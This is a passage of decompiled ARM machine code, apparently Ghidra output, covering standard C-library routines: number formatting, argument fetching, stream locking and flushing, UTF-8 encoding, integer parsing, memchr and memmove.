        pppppppbVar33 = (byte *******)((int)pppppppbVar33 + -1);
        *(byte *)pppppppbVar33 =
             (char)(byte *******)((uint)pppppppbVar8 / 10) * -10 + (char)pppppppbVar8 | 0x30;
        bVar35 = (byte *******)0x9 < pppppppbVar8;
        pppppppbVar8 = (byte *******)((uint)pppppppbVar8 / 10);
      } while (bVar35);
    }
    goto LAB_0005f538;
  }
  goto LAB_0005f804;
LAB_00060154:
  *(uint *)(param_5 + uVar34 * 4) = uVar16;
  goto LAB_0005e438;
switchD_0005e95c_caseD_58:
  uVar34 = 0;
  local_300 = (uint *)&DAT_00012408;
  pbVar30 = local_2f0;
  pppppppbVar33 = local_2d4;
  if (local_290 != (byte *******)0x0 || uStack_28c != 0) {
    uVar16 = uStack_28c;
    pppppppbVar8 = local_290;
    pppppppbVar17 = local_2dc;
    do {
      pppppppbVar33 = pppppppbVar17;
      uVar22 = (uint)pppppppbVar8 & 0xf;
      pppppppbVar8 = (byte *******)((uint)pppppppbVar8 >> 4 | uVar16 << 0x1c);
      uVar20 = uVar16 >> 4;
      uVar16 = uVar16 >> 4;
      *(byte *)pppppppbVar33 = "0123456789ABCDEF\n"[uVar22] | (byte)pbVar19 & 0x20;
      pppppppbVar17 = (byte *******)((int)pppppppbVar33 + -1);
    } while (pppppppbVar8 != (byte *******)0x0 || uVar20 != 0);
    if ((local_2f4 & 8) != 0) {
      uVar34 = 2;
      local_300 = (uint *)(&DAT_00012408 + ((uint)pbVar19 >> 4));
    }
  }
LAB_0005f538:
  if (((uint)local_2fc & (uint)((int)pbVar30 < 0)) != 0) goto LAB_00060160;
  if (local_2fc != (uint *)0x0) {
    local_2f4 = local_2f4 & 0xfffeffff;
  }
  pbVar31 = local_2f8;
  pppppppbVar8 = local_2d4;
  if ((local_290 == (byte *******)0x0 && uStack_28c == 0) && pbVar30 == (byte *)0x0) {
    pbVar19 = (byte *)0x0;
    pppppppbVar33 = local_2d4;
  }
  else {
    pbVar19 = (byte *)((int)local_2d4 +
                      ((uint)(local_290 == (byte *******)0x0 && uStack_28c == 0) -
                      (int)pppppppbVar33));
    if ((int)pbVar19 < (int)pbVar30) {
      pbVar19 = pbVar30;
    }
  }
LAB_0005f804:
  puVar28 = local_2b8;
  pbVar30 = (byte *)((int)pppppppbVar8 - (int)pppppppbVar33);
  if ((int)pbVar19 <= (int)pbVar30) {
    pbVar19 = pbVar30;
  }
  if ((int)pbVar19 <= (int)(uVar34 ^ 0x7fffffff)) {
    pbVar9 = pbVar19 + uVar34;
    uVar18 = 0x4b;
    if ((int)pbVar31 <= (int)pbVar9) {
      pbVar31 = pbVar9;
    }
    if ((int)((uint)ppppppbVar27 ^ 0x7fffffff) < (int)pbVar31) goto LAB_00060164;
    local_320 = local_2f4;
    FUN_00060354(local_2b8,0x20,pbVar31,pbVar9);
    if ((*puVar28 & 0x20) == 0) {
      FUN_000606e0(local_300,uVar34,puVar28);
    }
    local_320 = local_2f4 ^ 0x10000;
    FUN_00060354(puVar28,0x30,pbVar31,pbVar9);
    local_320 = 0;
    FUN_00060354(puVar28,0x30,pbVar19,pbVar30);
    if ((*puVar28 & 0x20) == 0) {
      FUN_000606e0(pppppppbVar33,pbVar30,puVar28);
    }
    local_320 = local_2f4 ^ 0x2000;
    FUN_00060354(puVar28,0x20,pbVar31,pbVar9);
    goto switchD_0005ecf4_caseD_5;
  }
LAB_00060160:
  uVar18 = 0x4b;
  goto LAB_00060164;
LAB_00060210:
  uVar18 = 0x16;
LAB_00060164:
  iVar11 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(undefined4 *)(iVar11 + -0x5c) = uVar18;
  return (byte ******)0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_00060218 @ 00060218
// ---------------------------------------------------------

void FUN_00060218(uint *param_1,undefined4 param_2,int *param_3)

{
  uint *puVar1;
  undefined8 *puVar2;
  char *pcVar3;
  short *psVar4;
  byte *pbVar5;
  ushort *puVar6;
  uint uVar7;
  uint uVar8;
  
  switch(param_2) {
  case 9:
    puVar1 = (uint *)*param_3;
    *param_3 = (int)(puVar1 + 1);
    *param_1 = *puVar1;
    return;
  case 10:
  case 0xd:
  case 0x17:
    puVar1 = (uint *)*param_3;
    *param_3 = (int)(puVar1 + 1);
    uVar7 = *puVar1;
    goto LAB_00060300;
  case 0xb:
  case 0xe:
  case 0x14:
  case 0x18:
    puVar1 = (uint *)*param_3;
    *param_3 = (int)(puVar1 + 1);
    uVar8 = 0;
    uVar7 = *puVar1;
    break;
  case 0xc:
  case 0x13:
  case 0x15:
  case 0x16:
    puVar1 = (uint *)(*param_3 + 7U & 0xfffffff8);
    *param_3 = (int)(puVar1 + 2);
    uVar7 = *puVar1;
    uVar8 = puVar1[1];
    break;
  case 0xf:
    psVar4 = (short *)*param_3;
    *param_3 = (int)(psVar4 + 2);
    uVar7 = (uint)*psVar4;
    goto LAB_00060300;
  case 0x10:
    puVar6 = (ushort *)*param_3;
    *param_3 = (int)(puVar6 + 2);
    uVar8 = 0;
    uVar7 = (uint)*puVar6;
    break;
  case 0x11:
    pcVar3 = (char *)*param_3;
    *param_3 = (int)(pcVar3 + 4);
    uVar7 = (uint)*pcVar3;
LAB_00060300:
    uVar8 = (int)uVar7 >> 0x1f;
    break;
  case 0x12:
    pbVar5 = (byte *)*param_3;
    *param_3 = (int)(pbVar5 + 4);
    uVar8 = 0;
    uVar7 = (uint)*pbVar5;
    break;
  case 0x19:
  case 0x1a:
    puVar2 = (undefined8 *)(*param_3 + 7U & 0xfffffff8);
    *param_3 = (int)(puVar2 + 1);
    *(undefined8 *)param_1 = *puVar2;
    return;
  default:
    return;
  }
  *param_1 = uVar7;
  param_1[1] = uVar8;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00060354 @ 00060354
// ---------------------------------------------------------

void FUN_00060354(byte *param_1,undefined4 param_2,int param_3,int param_4,uint param_5)

{
  uint uVar1;
  uint uVar2;
  undefined1 auStack_118 [256];
  
  if (param_3 <= param_4) {
    return;
  }
  if ((param_5 & 0x12000) == 0) {
    uVar2 = param_3 - param_4;
    uVar1 = uVar2;
    if (0xff < uVar2) {
      uVar1 = 0x100;
    }
    FUN_00061140(auStack_118,param_2,uVar1);
    for (; 0xff < uVar2; uVar2 = uVar2 - 0x100) {
      if ((*param_1 & 0x20) == 0) {
        FUN_000606e0(auStack_118,0x100,param_1);
      }
    }
    if ((*param_1 & 0x20) == 0) {
      FUN_000606e0(auStack_118,uVar2,param_1);
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_000603e8 @ 000603e8
// ---------------------------------------------------------

longlong FUN_000603e8(int param_1)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  uint uVar6;
  
  iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  puVar5 = (uint *)(param_1 + 0x4c);
  uVar3 = *(uint *)(iVar2 + -0x60);
  if ((*puVar5 & 0xbfffffff) == uVar3) {
    return (ulonglong)uVar3 << 0x20;
  }
  DataMemoryBarrier(0xb);
  while (*puVar5 == 0) {
    bVar1 = (bool)hasExclusiveAccess(puVar5);
    if (bVar1) {
      *puVar5 = uVar3;
      DataMemoryBarrier(0xb);
LAB_000604c4:
      return CONCAT44(uVar3,1);
    }
  }
  uVar6 = uVar3 | 0x40000000;
  DataMemoryBarrier(0xb);
LAB_00060438:
  do {
    DataMemoryBarrier(0xb);
    while (uVar4 = *puVar5, uVar4 == 0) {
      bVar1 = (bool)hasExclusiveAccess(puVar5);
      if (bVar1) {
        *puVar5 = uVar6;
        DataMemoryBarrier(0xb);
        goto LAB_000604c4;
      }
    }
    DataMemoryBarrier(0xb);
    if ((uVar4 & 0x40000000) == 0) {
      DataMemoryBarrier(0xb);
      do {
        uVar3 = *puVar5;
        if (uVar3 != uVar4) {
          DataMemoryBarrier(0xb);
          goto LAB_00060438;
        }
        bVar1 = (bool)hasExclusiveAccess(puVar5);
      } while (!bVar1);
      *puVar5 = uVar4 | 0x40000000;
      DataMemoryBarrier(0xb);
    }
    uVar3 = 0x80;
    software_interrupt(0);
    if (puVar5 == (uint *)0xffffffda) {
      uVar3 = 0;
      software_interrupt(0);
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_000604cc @ 000604cc
// ---------------------------------------------------------

undefined4 FUN_000604cc(uint *param_1)

{
  undefined4 uVar1;
  uint uVar2;
  
  param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
  if ((*param_1 & 8) == 0) {
    uVar2 = param_1[0xb];
    uVar1 = 0;
    param_1[1] = 0;
    param_1[2] = 0;
    param_1[7] = uVar2;
    param_1[4] = uVar2 + param_1[0xc];
    param_1[5] = uVar2;
  }
  else {
    *param_1 = *param_1 | 0x20;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}


// ---------------------------------------------------------
// Function: FUN_00060528 @ 00060528
// ---------------------------------------------------------

void FUN_00060528(void)

{
  FUN_0006243c(&DAT_00086838);
  FUN_00060558(DAT_00086834);
  FUN_00060558(DAT_00086834);
  FUN_00060558(DAT_00086834);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00060558 @ 00060558
// ---------------------------------------------------------

void FUN_00060558(int param_1)

{
  int iVar1;
  int iVar2;
  
  if (param_1 != 0) {
    if (-1 < *(int *)(param_1 + 0x4c)) {
      FUN_000603e8(param_1);
    }
    if (*(int *)(param_1 + 0x14) != *(int *)(param_1 + 0x1c)) {
      (**(code **)(param_1 + 0x24))(param_1,0,0);
    }
    iVar1 = *(int *)(param_1 + 8);
    if (*(int *)(param_1 + 4) != iVar1) {
      iVar2 = *(int *)(param_1 + 4) - iVar1;
      (**(code **)(param_1 + 0x28))(param_1,iVar1,iVar2,iVar2 >> 0x1f,1);
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_000605d0 @ 000605d0
// ---------------------------------------------------------

undefined4 FUN_000605d0(byte *param_1,uint param_2)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  
  if (param_1 == (byte *)0x0) {
    return 0;
  }
  if (0x7f < param_2) {
    iVar3 = coproc_movefrom_User_R_Thread_and_Process_ID();
    if (**(int **)(iVar3 + -0x18) != 0) {
      bVar1 = (byte)param_2;
      if (param_2 >> 0xb != 0) {
        if ((param_2 < 0xd800) || ((param_2 & 0xffffe000) == 0xe000)) {
          param_1[2] = bVar1 & 0x3f | 0x80;
          *param_1 = (byte)(param_2 >> 0xc) | 0xe0;
          param_1[1] = (byte)(param_2 >> 6) & 0x3f | 0x80;
          return 3;
        }
        if (param_2 - 0x10000 >> 0x14 == 0) {
          param_1[3] = bVar1 & 0x3f | 0x80;
          *param_1 = (byte)(param_2 >> 0x12) | 0xf0;
          param_1[2] = (byte)(param_2 >> 6) & 0x3f | 0x80;
          param_1[1] = (byte)(param_2 >> 0xc) & 0x3f | 0x80;
          return 4;
        }
LAB_000606a0:
        *(undefined4 *)(iVar3 + -0x5c) = 0x54;
        return 0xffffffff;
      }
      uVar2 = 2;
      param_1[1] = bVar1 & 0x3f | 0x80;
      param_2 = param_2 >> 6 | 0xc0;
      goto LAB_00060624;
    }
    if (param_2 >> 7 != 0x1bf) goto LAB_000606a0;
  }
  uVar2 = 1;
LAB_00060624:
  *param_1 = (byte)param_2;
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_000606e0 @ 000606e0
// ---------------------------------------------------------

void FUN_000606e0(int param_1,uint param_2,int param_3)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  
  iVar3 = *(int *)(param_3 + 0x10);
  if (iVar3 == 0) {
    iVar3 = FUN_000604cc(param_3);
    if (iVar3 != 0) {
      return;
    }
    iVar3 = *(int *)(param_3 + 0x10);
  }
  iVar1 = *(int *)(param_3 + 0x14);
  if ((uint)(iVar3 - iVar1) < param_2) {
                    /* WARNING: Could not recover jumptable at 0x00060720. Too many branches */
                    /* WARNING: Treating indirect jump as call */
    (**(code **)(param_3 + 0x24))(param_3,param_1,param_2);
    return;
  }
  if ((-1 < *(int *)(param_3 + 0x50)) && (uVar4 = param_2, param_2 != 0)) {
    do {
      if (*(char *)(param_1 + uVar4 + -1) == '\n') {
        uVar2 = (**(code **)(param_3 + 0x24))(param_3,param_1,uVar4);
        if (uVar2 < uVar4) {
          return;
        }
        iVar1 = *(int *)(param_3 + 0x14);
        param_2 = param_2 - uVar4;
        param_1 = param_1 + uVar4;
        break;
      }
      uVar4 = uVar4 - 1;
    } while (uVar4 != 0);
  }
  FUN_00036ed0(iVar1,param_1,param_2);
  *(uint *)(param_3 + 0x14) = *(int *)(param_3 + 0x14) + param_2;
  return;
}


// ---------------------------------------------------------
// Function: FUN_000607b8 @ 000607b8
// ---------------------------------------------------------

undefined4 FUN_000607b8(int *param_1)

{
  int iVar1;
  uint uVar2;
  double in_d0;
  
  uVar2 = (uint)((int)((ulonglong)in_d0 >> 0x20) << 1) >> 0x15;
  if (uVar2 == 0x7ff) {
    return SUB84(in_d0,0);
  }
  if (uVar2 == 0) {
    if (in_d0 == 0.0) {
      iVar1 = 0;
    }
    else {
      uVar2 = FUN_000607b8(SUB84(in_d0 * DAT_00060828,0),param_1);
      in_d0 = (double)(ulonglong)uVar2;
      iVar1 = *param_1 + -0x40;
    }
    *param_1 = iVar1;
    return SUB84(in_d0,0);
  }
  *param_1 = uVar2 - 0x3fe;
  return SUB84(in_d0,0);
}


// ---------------------------------------------------------
// Function: FUN_00060830 @ 00060830
// ---------------------------------------------------------

int FUN_00060830(byte *param_1)

{
  bool bVar1;
  byte *pbVar2;
  uint uVar3;
  int iVar4;
  
  do {
    do {
      pbVar2 = param_1;
      param_1 = pbVar2 + 1;
      uVar3 = (uint)*pbVar2;
    } while (uVar3 == 0x20);
  } while (0xfffffffa < uVar3 - 0xe);
  bVar1 = true;
  if (uVar3 != 0x2b) {
    if (uVar3 != 0x2d) goto LAB_00060870;
    bVar1 = false;
  }
  uVar3 = (uint)*param_1;
  pbVar2 = param_1;
LAB_00060870:
  iVar4 = 0;
  while (uVar3 - 0x30 < 10) {
    pbVar2 = pbVar2 + 1;
    iVar4 = iVar4 * 10 - (uVar3 - 0x30);
    uVar3 = (uint)*pbVar2;
  }
  if (bVar1) {
    iVar4 = -iVar4;
  }
  return iVar4;
}


// ---------------------------------------------------------
// Function: FUN_000608ac @ 000608ac
// ---------------------------------------------------------

int FUN_000608ac(byte *param_1)

{
  ulonglong uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  bool bVar8;
  undefined1 auStack_b8 [4];
  byte *local_b4;
  undefined4 local_b0;
  byte *local_8c;
  byte *local_50;
  undefined8 local_48;
  undefined8 uStack_40;
  
  local_48 = 0;
  uStack_40 = 0;
  local_b0 = 0xffffffff;
  local_50 = (byte *)0xffffffff;
  local_b4 = param_1;
  local_8c = param_1;
  do {
    if (local_b4 == local_50) {
      uVar2 = FUN_00060b18(auStack_b8);
    }
    else {
      uVar2 = (uint)*local_b4;
      local_b4 = local_b4 + 1;
    }
  } while ((uVar2 - 9 < 5) || (uVar2 == 0x20));
  if (uVar2 == 0x2b || uVar2 == 0x2d) {
    uVar7 = 0;
    if (uVar2 == 0x2d) {
      uVar7 = 0xffffffff;
    }
    if (local_b4 == local_50) {
      uVar2 = FUN_00060b18(auStack_b8);
    }
    else {
      uVar2 = (uint)*local_b4;
      local_b4 = local_b4 + 1;
    }
  }
  else {
    uVar7 = 0;
  }
  if ((byte)(&DAT_00026d43)[uVar2] < 10) {
    uVar2 = uVar2 - 0x30;
    uVar6 = 0;
    if (uVar2 < 10) {
      do {
        if (local_b4 == local_50) {
          uVar3 = FUN_00060b18(auStack_b8);
        }
        else {
          uVar3 = (uint)*local_b4;
          local_b4 = local_b4 + 1;
        }
        uVar6 = uVar2 + uVar6 * 10;
        uVar2 = uVar3 - 0x30;
        bVar8 = 8 < uVar2;
        if (uVar2 < 10) {
          bVar8 = 0x19999998 < uVar6;
        }
      } while (!bVar8);
    }
    if (uVar2 < 10) {
      uVar1 = (ulonglong)uVar6;
      do {
        uVar1 = uVar1 * 10 + (ulonglong)uVar2;
        uVar6 = (uint)uVar1;
        uVar3 = (uint)(uVar1 >> 0x20);
        if (local_b4 == local_50) {
          uVar4 = FUN_00060b18(auStack_b8);
        }
        else {
          uVar4 = (uint)*local_b4;
          local_b4 = local_b4 + 1;
        }
        uVar2 = uVar4 - 0x30;
        if ((9 < uVar2) || (0x19999999 < uVar3 || uVar3 + 0xe6666667 < (uint)(0x99999999 < uVar6)))
        {
          if (9 < uVar2) goto LAB_00060aec;
          break;
        }
      } while (!CARRY4((uint)(uVar1 * 10 >> 0x20),(uint)CARRY4(uVar2,(uint)(uVar1 * 10))));
      if ((byte)(&DAT_00026d43)[uVar4] < 10) {
        do {
          if (local_b4 == local_50) {
            uVar2 = FUN_00060b18(auStack_b8);
          }
          else {
            uVar2 = (uint)*local_b4;
            local_b4 = local_b4 + 1;
          }
        } while ((byte)(&DAT_00026d43)[uVar2] < 10);
        uVar7 = 0;
        uVar6 = 0xffffffff;
        iVar5 = coproc_movefrom_User_R_Thread_and_Process_ID();
        *(undefined4 *)(iVar5 + -0x5c) = 0x22;
      }
      else {
LAB_00060aec:
        if (uVar3 != 0) {
          iVar5 = coproc_movefrom_User_R_Thread_and_Process_ID();
          *(undefined4 *)(iVar5 + -0x5c) = 0x22;
          return -1;
        }
      }
    }
    iVar5 = (uVar7 ^ uVar6) - uVar7;
  }
  else {
    iVar5 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar5 + -0x5c) = 0x16;
    iVar5 = 0;
  }
  return iVar5;
}


// ---------------------------------------------------------
// Function: FUN_00060b18 @ 00060b18
// ---------------------------------------------------------

void FUN_00060b18(uint *param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  uint *puVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  undefined1 local_21;
  
  puVar5 = param_1 + 0x1e;
  uVar3 = param_1[1];
  uVar4 = param_1[0xb];
  uVar7 = uVar3 - uVar4;
  uVar1 = param_1[0x1d];
  uVar10 = *puVar5 + uVar7;
  iVar8 = param_1[0x1f] + ((int)uVar7 >> 0x1f) + (uint)CARRY4(*puVar5,uVar7);
  puVar6 = param_1 + 0x1c;
  uVar7 = *puVar6;
  if ((uVar7 == 0 && uVar1 == 0) ||
     ((int)(iVar8 - (uVar1 + (uVar10 < uVar7))) < 0 !=
      (SBORROW4(iVar8,uVar1) != SBORROW4(iVar8 - uVar1,(uint)(uVar10 < uVar7))))) {
    param_1[0x12] = param_1[0x12] - 1 | param_1[0x12];
    if (param_1[5] != param_1[7]) {
      (*(code *)param_1[9])(param_1,0,0);
    }
    uVar1 = *param_1;
    param_1[7] = 0;
    param_1[4] = 0;
    param_1[5] = 0;
    if ((uVar1 & 4) == 0) {
      param_1[1] = param_1[0xb] + param_1[0xc];
      param_1[2] = param_1[0xb] + param_1[0xc];
      if (((uVar1 & 0x10) == 0) && (iVar2 = (*(code *)param_1[8])(param_1,&local_21,1), iVar2 == 1))
      {
        uVar7 = uVar10 + 1;
        uVar3 = *puVar6;
        iVar8 = iVar8 + (uint)(0xfffffffe < uVar10);
        uVar1 = param_1[1];
        uVar4 = param_1[2];
        if (uVar3 != 0 || param_1[0x1d] != 0) {
          uVar9 = uVar3 - uVar7;
          uVar10 = uVar4 - uVar1;
          iVar11 = param_1[0x1d] - (iVar8 + (uint)(uVar3 < uVar7));
          iVar2 = (int)uVar10 >> 0x1f;
          if ((int)(iVar11 - (iVar2 + (uint)(uVar9 < uVar10))) < 0 !=
              (SBORROW4(iVar11,iVar2) != SBORROW4(iVar11 - iVar2,(uint)(uVar9 < uVar10)))) {
            uVar4 = uVar1 + uVar9;
          }
        }
        param_1[0x1a] = uVar4;
        uVar3 = param_1[0xb] - uVar1;
        *puVar5 = uVar7 + uVar3;
        param_1[0x1f] = iVar8 + ((int)uVar3 >> 0x1f) + (uint)CARRY4(uVar7,uVar3);
        if (uVar1 <= param_1[0xb]) {
          *(undefined1 *)(uVar1 - 1) = local_21;
        }
        return;
      }
    }
    else {
      *param_1 = uVar1 | 0x20;
    }
    uVar3 = param_1[1];
    uVar4 = param_1[0xb];
  }
  param_1[0x1a] = uVar3;
  uVar4 = uVar4 - uVar3;
  *puVar6 = 0xffffffff;
  param_1[0x1d] = 0xffffffff;
  *puVar5 = uVar10 + uVar4;
  param_1[0x1f] = iVar8 + ((int)uVar4 >> 0x1f) + (uint)CARRY4(uVar10,uVar4);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00060c84 @ 00060c84
// ---------------------------------------------------------

uint * FUN_00060c84(uint *param_1,uint param_2)

{
  char cVar1;
  uint *puVar2;
  uint uVar3;
  uint uVar4;
  
  uVar3 = param_2;
  if (param_2 != 0) {
    uVar3 = 1;
  }
  puVar2 = param_1;
  uVar4 = param_2;
  if (((uint)param_1 & 3) == 0 || param_2 == 0) {
LAB_00060cd4:
    if (uVar3 == 0) {
      return (uint *)0x0;
    }
    cVar1 = (char)*puVar2;
  }
  else {
    if ((char)*param_1 == '\0') goto LAB_00060d3c;
    uVar4 = param_2 - 1;
    puVar2 = (uint *)((int)param_1 + 1);
    uVar3 = uVar4;
    if (uVar4 != 0) {
      uVar3 = 1;
    }
    if (((uint)puVar2 & 3) == 0 || uVar4 == 0) goto LAB_00060cd4;
    if (*(char *)puVar2 == '\0') goto LAB_00060d3c;
    uVar4 = param_2 - 2;
    puVar2 = (uint *)((int)param_1 + 2);
    uVar3 = uVar4;
    if (uVar4 != 0) {
      uVar3 = 1;
    }
    if (((uint)puVar2 & 3) == 0 || uVar4 == 0) goto LAB_00060cd4;
    if (*(char *)puVar2 == '\0') goto LAB_00060d3c;
    uVar4 = param_2 - 3;
    puVar2 = (uint *)((int)param_1 + 3);
    uVar3 = uVar4;
    if (uVar4 != 0) {
      uVar3 = 1;
    }
    if (((uint)puVar2 & 3) == 0 || uVar4 == 0) goto LAB_00060cd4;
    if (*(char *)puVar2 == '\0') goto LAB_00060d3c;
    uVar4 = param_2 - 4;
    if (uVar4 == 0) {
      return (uint *)0x0;
    }
    puVar2 = param_1 + 1;
    cVar1 = (char)*puVar2;
  }
  if (cVar1 != '\0') {
    for (; 3 < uVar4; uVar4 = uVar4 - 4) {
      if ((~*puVar2 & 0x80808080 & *puVar2 + 0xfefefeff) != 0) goto LAB_00060d3c;
      puVar2 = puVar2 + 1;
    }
  }
  if (uVar4 == 0) {
    return (uint *)0x0;
  }
LAB_00060d3c:
  do {
    if ((char)*puVar2 == '\0') {
      return puVar2;
    }
    uVar4 = uVar4 - 1;
    puVar2 = (uint *)((int)puVar2 + 1);
  } while (uVar4 != 0);
  return (uint *)0x0;
}


// ---------------------------------------------------------
// Function: FUN_00060ddc @ 00060ddc
// ---------------------------------------------------------

void FUN_00060ddc(undefined8 *param_1,undefined8 *param_2,undefined8 *param_3)

{
  byte bVar1;
  undefined8 *puVar2;
  undefined8 *puVar3;
  undefined4 *puVar4;
  uint uVar5;
  undefined8 *puVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  undefined8 *puVar10;
  bool bVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  
  if (param_1 == param_2) {
    return;
  }
  puVar6 = (undefined8 *)((int)param_1 + (int)param_3);
  if ((uint)((int)param_2 - (int)puVar6) <= (uint)((int)param_3 * -2)) {
    FUN_00036ed0();
    return;
  }
  uVar9 = (uint)param_2 ^ (uint)param_1;
  if (param_2 <= param_1) {
    puVar2 = param_3;
    if ((uVar9 & 3) == 0) {
      if (((uint)puVar6 & 3) != 0) {
        if (param_3 == (undefined8 *)0x0) {
          return;
        }
        puVar2 = (undefined8 *)((int)param_3 + -1);
        uVar9 = (uint)*(byte *)((int)param_2 + (int)puVar2);
        *(byte *)((int)param_1 + (int)puVar2) = *(byte *)((int)param_2 + (int)puVar2);
        puVar6 = puVar2;
        if (((uint)((int)param_1 + (int)puVar2) & 3) != 0) {
          if (puVar2 == (undefined8 *)0x0) {
            return;
          }
          puVar2 = (undefined8 *)((int)param_3 + -2);
          uVar9 = (uint)*(byte *)((int)param_2 + (int)puVar2);
          *(byte *)((int)param_1 + (int)puVar2) = *(byte *)((int)param_2 + (int)puVar2);
          puVar6 = puVar2;
          if (((uint)((int)param_1 + (int)puVar2) & 3) != 0) {
            if (puVar2 == (undefined8 *)0x0) {
              return;
            }
            puVar2 = (undefined8 *)((int)param_3 + -3);
            uVar9 = (uint)*(byte *)((int)param_2 + (int)puVar2);
            *(byte *)((int)param_1 + (int)puVar2) = *(byte *)((int)param_2 + (int)puVar2);
            puVar6 = puVar2;
            if (((uint)((int)param_1 + (int)puVar2) & 3) != 0) {
              if (puVar2 == (undefined8 *)0x0) {
                return;
              }
              puVar2 = (undefined8 *)((int)param_3 + -4);
              bVar1 = *(byte *)((int)param_2 + (int)puVar2);
              *(byte *)((int)param_1 + (int)puVar2) = bVar1;
              puVar6 = (undefined8 *)(uint)bVar1;
            }
          }
        }
      }
      if ((undefined8 *)0x3 < puVar2) {
        puVar4 = (undefined4 *)((int)puVar2 + -4);
        bVar11 = puVar4 == (undefined4 *)0xc;
        if ((undefined4 *)0xb < puVar4) {
          uVar9 = (int)param_2 - (int)param_1;
          bVar11 = uVar9 == 0xf;
        }
        if (((undefined4 *)0xb < puVar4 && 0xe < uVar9) && !bVar11) {
          uVar5 = ((uint)puVar4 >> 2) + 1;
          uVar8 = uVar5 & 0xfffffffc;
          puVar6 = (undefined8 *)((int)param_2 + (int)(puVar2 + -2));
          puVar3 = (undefined8 *)((int)param_1 + (int)(puVar2 + -2));
          uVar9 = uVar8;
          do {
            uVar12 = *puVar6;
            uVar13 = puVar6[1];
            puVar6 = puVar6 + -2;
            uVar9 = uVar9 - 4;
            *puVar3 = uVar12;
            puVar3[1] = uVar13;
            puVar3 = puVar3 + -2;
          } while (uVar9 != 0);
          puVar2 = (undefined8 *)((int)puVar2 + uVar8 * -4);
          if (uVar5 == uVar8) goto LAB_00060e7c;
        }
        puVar6 = (undefined8 *)((int)param_2 + -4);
        do {
          *(undefined4 *)((int)((int)param_1 + -4) + (int)puVar2) =
               *(undefined4 *)((int)puVar6 + (int)puVar2);
          puVar2 = (undefined8 *)((int)puVar2 + -4);
        } while ((undefined8 *)0x3 < puVar2);
      }
    }
LAB_00060e7c:
    if (puVar2 == (undefined8 *)0x0) {
      return;
    }
    if ((undefined8 *)0xf < puVar2) {
      puVar6 = (undefined8 *)((int)param_2 - (int)param_1);
    }
    if ((undefined8 *)0xf < puVar2 && (undefined8 *)0xf < puVar6) {
      iVar7 = 0;
      do {
        puVar6 = (undefined8 *)((undefined1 *)((int)param_2 + (int)(puVar2 + -2)) + iVar7);
        uVar12 = puVar6[1];
        puVar3 = (undefined8 *)((undefined1 *)((int)param_1 + (int)(puVar2 + -2)) + iVar7);
        iVar7 = iVar7 + -0x10;
        *puVar3 = *puVar6;
        puVar3[1] = uVar12;
      } while ((undefined8 *)-iVar7 != (undefined8 *)((uint)puVar2 & 0xfffffff0));
      if (puVar2 == (undefined8 *)((uint)puVar2 & 0xfffffff0)) {
        return;
      }
      puVar2 = (undefined8 *)((uint)puVar2 & 0xf);
    }
    iVar7 = 1 - (int)puVar2;
    do {
      *(undefined1 *)((int)param_1 - iVar7) = *(undefined1 *)((int)param_2 - iVar7);
      iVar7 = iVar7 + 1;
    } while (iVar7 != 1);
    return;
  }
  if ((uVar9 & 3) == 0) {
    puVar2 = param_2;
    puVar3 = param_1;
    puVar10 = param_3;
    if (((uint)param_1 & 3) != 0) {
      if (param_3 == (undefined8 *)0x0) {
        return;
      }
      puVar3 = (undefined8 *)((int)param_1 + 1);
      puVar6 = (undefined8 *)((int)param_2 + 1);
      puVar10 = (undefined8 *)((int)param_3 + -1);
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      puVar2 = puVar6;
      if (((uint)puVar3 & 3) != 0) {
        if (puVar10 == (undefined8 *)0x0) {
          return;
        }
        *(undefined1 *)((int)param_1 + 1) = *(undefined1 *)((int)param_2 + 1);
        if (((uint)((int)param_1 + 2) & 3) == 0) {
          puVar2 = (undefined8 *)((int)param_2 + 2);
          puVar3 = (undefined8 *)((int)param_1 + 2);
          puVar10 = (undefined8 *)((int)param_3 + -2);
        }
        else {
          if ((undefined8 *)((int)param_3 + -2) == (undefined8 *)0x0) {
            return;
          }
          *(undefined1 *)((int)param_1 + 2) = *(undefined1 *)((int)param_2 + 2);
          if (((uint)((int)param_1 + 3) & 3) == 0) {
            puVar2 = (undefined8 *)((int)param_2 + 3);
            puVar3 = (undefined8 *)((int)param_1 + 3);
            puVar10 = (undefined8 *)((int)param_3 + -3);
          }
          else {
            if ((undefined8 *)((int)param_3 + -3) == (undefined8 *)0x0) {
              return;
            }
            *(undefined1 *)((int)param_1 + 3) = *(undefined1 *)((int)param_2 + 3);
            puVar2 = (undefined8 *)((int)param_2 + 4);
            puVar3 = (undefined8 *)((int)param_1 + 4);
            puVar10 = (undefined8 *)((int)param_3 + -4);
          }
        }
      }
    }
    param_2 = puVar2;
    param_1 = puVar3;
    param_3 = puVar10;
    if ((undefined8 *)0x3 < puVar10) {
      puVar4 = (undefined4 *)((int)puVar10 + -4);
      bVar11 = puVar4 == (undefined4 *)0xc;
      if ((undefined4 *)0xb < puVar4) {
        puVar6 = (undefined8 *)((int)puVar3 - (int)puVar2);
        bVar11 = puVar6 == (undefined8 *)0xf;
      }
      if (((undefined4 *)0xb < puVar4 && (undefined8 *)0xe < puVar6) && !bVar11) {
        uVar5 = ((uint)puVar4 >> 2) + 1;
        uVar8 = uVar5 & 0xfffffffc;
